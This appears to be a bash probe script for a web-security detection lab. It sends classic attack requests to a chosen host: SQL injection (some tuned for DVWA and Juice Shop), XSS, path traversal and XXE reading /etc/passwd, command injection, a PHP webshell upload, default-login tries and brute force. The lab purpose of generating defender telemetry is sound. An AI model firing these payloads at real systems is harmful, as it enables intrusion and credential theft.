#!/usr/bin/env bash
# Predefined web attack probe (runs inside the attacker container).
#
# Sends crafted HTTP requests for a given technique. Each request lands in the
# target's access.log, which is the telemetry a defender would correlate. The
# payloads are classic, URL-encoded test strings; harmless on the isolated lab
# network. Lab use only.
#
#   http_probe.sh <host> <mode> [port]
set -u
host="${1:?host}"
mode="${2:?mode}"
port="${3:-80}"
base="http://${host}:${port}"

# GET a path, printing the status so the run log stays readable.
get() { curl -s -o /dev/null -w "%{http_code} ${1}\n" "${base}${1}" || true; }
# POST form data to a path.
post() { curl -s -o /dev/null -w "%{http_code} POST ${1}\n" -d "${2}" "${base}${1}" || true; }

case "$mode" in
  git_dump)
    for p in /.git/HEAD /.git/config /.git/index /.git/logs/HEAD; do get "$p"; done ;;
  backup_hunt)
    for p in /backup.zip /backup.tar.gz /db.sql /site.bak /.env /config.php.bak; do get "$p"; done ;;
  api_enum)
    for p in /api /api/v1 /api/v2 /api/users /api/users/1 /api/products /api/orders \
             /rest /rest/user/login /graphql /swagger.json /swagger-ui /openapi.json \
             /.well-known/openapi.json /v2/api-docs /actuator /actuator/health; do get "$p"; done ;;
  sqli_login)
    post "/login" "username=admin'--&password=x"
    post "/login" "username=admin'%20OR%20'1'='1&password=x" ;;
  sqli_union)
    get "/product?id=1%20UNION%20SELECT%20username,password%20FROM%20users--"
    get "/search?q=%27%20UNION%20SELECT%20NULL--" ;;
  sql_injection)
    # Targeted SQLi on the endpoints DVWA and Juice Shop actually expose, so the
    # probe lands on a real vulnerable parameter rather than a generic guess.
    get "/vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit"
    get "/vulnerabilities/sqli/?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users--%20-&Submit=Submit"
    get "/rest/products/search?q=apple%27))%20UNION%20SELECT%20id,email,password,NULL,NULL,NULL,NULL,NULL,NULL%20FROM%20Users--" ;;
  xss_reflected)
    get "/search?q=%3Cscript%3Ealert(1)%3C/script%3E" ;;
  xss_stored)
    post "/comment" "body=%3Cscript%3Ealert(document.cookie)%3C/script%3E" ;;
  lfi)
    get "/index.php?page=/etc/passwd%00"
    get "/?file=....//....//....//etc/passwd" ;;
  path_traversal)
    get "/files/../../../../etc/passwd"
    get "/download?f=..%2f..%2f..%2fetc%2fpasswd" ;;
  cmd_injection)
    get "/ping?host=127.0.0.1;id"
    get "/ping?host=127.0.0.1%7Cwhoami" ;;
  ssti)
    get "/greet?name=%7B%7B7*7%7D%7D"
    get "/greet?name=%24%7B7*7%7D" ;;
  xxe)
    curl -s -o /dev/null -w "%{http_code} XXE POST /xml\n" -H "Content-Type: application/xml" \
      --data '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' \
      "${base}/xml" || true ;;
  open_redirect)
    get "/redirect?url=https://evil.example" ;;
  idor_enum)
    for id in 1 2 3 4 5 1000 1001; do get "/api/users/${id}"; get "/account?id=${id}"; done ;;
  file_upload_webshell)
    curl -s -o /dev/null -w "%{http_code} UPLOAD POST /upload\n" \
      -F "file=@-;filename=shell.php;type=application/x-php" <<<'<?php echo 1; ?>' \
      "${base}/upload" || true ;;
  default_login)
    for pair in "admin:admin" "admin:password" "root:root" "user:user"; do
      post "/login" "username=${pair%%:*}&password=${pair##*:}"
    done ;;
  http_login_bruteforce)
    for i in $(seq 1 20); do post "/login" "username=admin&password=wrong-${i}"; done ;;
  *)
    echo "http_probe: unknown mode '${mode}'" >&2; exit 2 ;;
esac

echo "done: ${mode} against ${base}"
